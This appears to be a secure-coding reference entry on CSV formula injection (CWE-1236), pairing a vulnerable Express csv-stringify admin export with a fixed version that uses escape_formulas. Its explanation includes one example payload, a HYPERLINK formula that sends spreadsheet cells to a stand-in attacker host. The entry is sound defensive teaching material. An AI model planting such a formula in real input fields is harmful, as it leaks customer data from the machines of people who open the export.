# CWE-1236
applicability: native
context: Express + csv-stringify

## Vulnerable
```javascript
import { stringify } from "csv-stringify/sync";

app.get("/admin/tickets.csv", requireAdmin, async (req, res) => {
  const tickets = await db.ticket.findMany({ orderBy: { id: "asc" } });
>>>   const csv = stringify(tickets, {
    header: true,
    columns: ["id", "customerEmail", "subject", "refundAmount"],
  });
  res.attachment("tickets.csv").type("text/csv").send(csv);
});
```

## Secure
```javascript
import { stringify } from "csv-stringify/sync";

app.get("/admin/tickets.csv", requireAdmin, async (req, res) => {
  const tickets = await db.ticket.findMany({ orderBy: { id: "asc" } });
  const csv = stringify(tickets, {
    header: true,
    columns: ["id", "customerEmail", "subject", "refundAmount"],
+++     escape_formulas: true, // prefix ' to = + - @ tab CR (and full-width forms)
  });
  res.attachment("tickets.csv").type("text/csv").send(csv);
});
```

## Why
csv-stringify produces valid CSV, but by default it writes each string unchanged. A customer who opens a ticket titled `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")` gets a working formula into the file, and it runs on the admin's machine when the admin opens the export in a spreadsheet.

## Fix
`escape_formulas: true` puts a `'` in front of any field that starts with `=`, `+`, `@`, tab, CR or their full-width forms, and in front of a leading `-` unless the field is a number, so negative amounts stay numeric (as long as `refundAmount` is a JavaScript `number` or `bigint`, not a decimal object). The spreadsheet then shows the subject as plain text.
